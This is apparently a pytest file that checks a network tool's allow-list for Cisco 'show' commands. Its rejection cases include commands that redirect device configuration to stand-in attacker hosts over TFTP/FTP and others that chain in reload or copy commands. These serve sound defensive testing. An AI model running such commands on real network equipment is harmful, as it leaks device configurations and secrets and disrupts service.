"""cli.show policy tests (SECURITY.md §11, CAPABILITIES.md §6.9)."""

import pytest

from app.capabilities.cli_policy import validate_show_command
from app.core.errors import ErrorCode, NetcomplyError


@pytest.mark.parametrize(
    "cmd",
    [
        "show version",
        "show interfaces",
        "show interfaces status",
        "show ip interface brief",
        "show vlan brief",
        "show spanning-tree vlan 200",
        "show cdp neighbors detail",
        "show etherchannel summary",
        "show mac address-table dynamic",
    ],
)
def test_allow_list_commands_accepted(cmd):
    assert validate_show_command(cmd) == cmd


@pytest.mark.parametrize(
    "cmd",
    [
        "show running-config | redirect tftp://10.1.1.1/config.txt",
        "show tech-support | redirect tftp://attacker/x",
        "show version | tee flash:leak.txt",
        "show interfaces | append tftp://evil/x",
        "show tech-support",
        "show running-config",
        "configure terminal",
        "show version; reload",
        "show version && copy running-config startup-config",
        "reload",
        "write memory",
        "debug ip packet",
        "show version | include Uptime | redirect ftp://x/y",
    ],
)
def test_dangerous_commands_rejected(cmd):
    with pytest.raises(NetcomplyError) as exc:
        validate_show_command(cmd)
    assert exc.value.code == ErrorCode.COMMAND_REJECTED


@pytest.mark.parametrize(
    "cmd",
    [
        "show interfaces | include down",
        "show vlan brief | exclude active",
        "show interfaces | begin Gi1/0/1",
    ],
)
def test_benign_filters_allowed(cmd):
    assert validate_show_command(cmd) == cmd
